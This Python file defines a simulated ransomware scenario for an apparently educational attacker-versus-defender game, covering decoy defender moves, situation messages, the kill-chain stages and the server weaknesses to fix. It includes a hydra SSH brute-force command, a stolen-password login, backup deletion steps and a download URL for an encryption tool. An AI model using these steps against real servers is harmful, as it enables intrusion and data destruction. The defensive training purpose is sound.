        title="Guess the administrator's password",
        command=f"hydra -l root -P wordlist.txt ssh://{TARGET}",
        output="[STATUS] attack finished\n0 of 1 target completed, 0 valid password found",
        summary="The server does not let root in with a password.",
        lesson="An ordinary account is enough here, because it can already change every shared file.",
        typed=("hydra|medusa|ncrack *",),
        seconds=600,
    ),
    decoy(
        id="restart_server",
        side="defender",
        title="Restart the file sharing service",
        command="sudo systemctl restart smbd",
        output="",
        summary="File sharing is back. Nothing about the attacker changed.",
        lesson="The attacker is not using file sharing, so restarting it does not touch their session.",
        typed=("systemctl|service restart *", "reboot"),
        prompt=ADMIN,
    ),
    decoy(
        id="warn_staff",
        side="defender",
        title="Send a warning to everyone",
        command='echo "Please watch out for strange emails" | sudo wall',
        output="Broadcast message from admin@files01",
        summary="Staff have been warned. The attacker already has the password they need.",
        lesson="Warnings help prevent the next stolen password. They do nothing about the one in use now.",
        typed=("wall", "echo|printf wall", "mail *"),
        prompt=ADMIN,
    ),
    decoy(
        id="check_disk",
        side="defender",
        title="Check the disk space",
        command="df -h /srv",
        output="Filesystem  Size  Used Avail Use% Mounted on\n/dev/sdb1   1.8T  640G  1.1T  37% /srv",
        summary="There is plenty of space.",
        lesson="Encrypted files are about as large as the originals, so disk space gives nothing away.",
        typed=("df",),
        prompt=ADMIN,
    ),
)


def situation(w: OfficeWorld, side: Side) -> list[str]:
    if side == "defender":
        found = [
            ("login" in w.seen, f"Someone outside the office has used {USER}'s account."),
            (w.encrypting, "Staff report that shared files stop opening, one after another."),
            (0 < w.encrypted < 1 and not w.encrypting, "Staff report that some of the shared files do not open any more."),
            (w.encrypted >= 1, "Staff report that none of the shared files open any more."),
            ("tool" in w.found, "The attacker's program is at /tmp/locker."),
            ("key" in w.found, f"An unknown key opens {USER}'s account."),
            ("backups" in w.seen, "The nightly backups were deleted."),
            (w.locked, f"{USER}'s account is locked."),
            (w.isolated, "The server is cut off from the network."),
            (w.second_factor, "Password logins need a second factor."),
            (not w.shares_open, "People can change only their own team's folders."),
            (not w.programs_anywhere, "Programs in the temporary folder cannot run."),
            (w.backups_protected, "The backup folder is protected."),
            (w.separate_copy, "There is a copy of the files on another machine."),
            (not w.own_keys_allowed, "Only approved keys work."),
        ]
        return w.defender_address_facts() + [text for yes, text in found if yes]
    found = [
        (not w.been_inside and not w.password_refused, f"You have a stolen login: {USER}, password {PASSWORD}."),
        (_inside(w), f"You have an open session as {USER} on the server."),
        (w.been_inside and not _inside(w), "Your session on the server was closed."),
        (w.password_refused, "The stolen password no longer gets you in."),
        (w.shares_found and not w.shares_refused, f"{USER} can change every folder in /srv/shares."),
        (w.shares_refused, f"{USER} can no longer change the shared folders."),
        (w.has_key and not w.key_refused, f"Your spare key is listed for {USER}'s account."),
        (w.key_refused, "Your spare key was refused."),
        (_inside(w) and w.tool_ready and not w.programs_refused, "Your program is ready at /tmp/locker."),
        (w.programs_refused, "The server refuses to run your program."),
        (w.backups_deleted, "The nightly backups are deleted."),
        (w.backups_refused, "The backups cannot be deleted."),
        (0 < w.encrypted < 1, f"{w.encrypted:.0%} of the shared files are encrypted."),
        (w.encrypted >= 1, "All of the shared files are encrypted."),
    ]
    return w.attacker_address_facts() + [text for yes, text in found if yes]


def new_world(rng: random.Random) -> OfficeWorld:
    return OfficeWorld(addresses=pick_addresses(rng, (1, 2, 3, 3)), fast_tool=rng.random() < 0.2)


SCENARIO = Scenario(
    id="ransomware",
    name="Ransomware",
    summary=(
        "An attacker logs in to an office file server with a stolen password, deletes the backups "
        "and encrypts the shared files."
    ),
    attacker_goal="Encrypt every shared file and leave the office with no backup to restore from.",
    defender_goal="Notice the intruder, get them out, close every way back in and keep the shared files usable.",
    attacker_brief=(
        f"Your target is an office file server at {TARGET}. You bought a stolen SSH login: {USER}, password {PASSWORD}. "
        "Shared files are in /srv/shares and backups in /srv/backups. Your encryption program can be downloaded from "
        "http://192.0.2.10/locker."
    ),
    defender_brief=(
        f"You look after files01, the file server of a small office. Staff log in over SSH from the office network, {OFFICE}. "
        "Shared files are in /srv/shares and nightly backups in /srv/backups, on the same server. "
        "A second machine at 203.0.113.9 has space for a copy: backup@203.0.113.9:/vault/."
    ),
    situation=situation,
    evidence=lambda w: set(w.seen) - {"probe"},
    asset="Shared files",
    asset_lost_word="Encrypted",
    defender_prompt=ADMIN,
    cleanup_turns=20,
    stages=(
        Stage("login", "Log in"),
        Stage("look", "Find files"),
        Stage("stay", "Spare key"),
        Stage("tool", "Bring program"),
        Stage("backups", "Kill backups"),
        Stage("encrypt", "Encrypt"),
    ),
    vulnerabilities=(
        Vulnerability(
            "no_second_factor",
            "Password is enough to log in",
            "Anyone with a stolen password can log in from anywhere.",
            lambda w: not w.second_factor,
        ),
        Vulnerability(
            "open_shares",
            "Everyone can change every file",
            "An ordinary account can change all the shared folders.",
            lambda w: w.shares_open,
        ),
        Vulnerability(
            "own_keys",
            "Users can add their own keys",
            "Anyone who is logged in can add a key that opens the account later.",
            lambda w: w.own_keys_allowed,
        ),
        Vulnerability(
            "programs_anywhere",
            "Programs run from anywhere",
            "The server runs programs that a user has just downloaded.",
            lambda w: w.programs_anywhere,
        ),
        Vulnerability(
            "reachable_backups",
            "Backups can be deleted",
            "The backups are on the same server and open to ordinary accounts.",
            lambda w: not w.backups_protected,
        ),
        Vulnerability(
            "no_separate_copy",
            "No separate copy",
            "No copy of the files is kept on another machine.",
            lambda w: not w.separate_copy,
        ),
    ),
    moves=ATTACKER_MOVES + DEFENDER_MOVES + DECOYS,
    new_world=new_world,
    attacker_has_way_in=attacker_has_way_in,
)
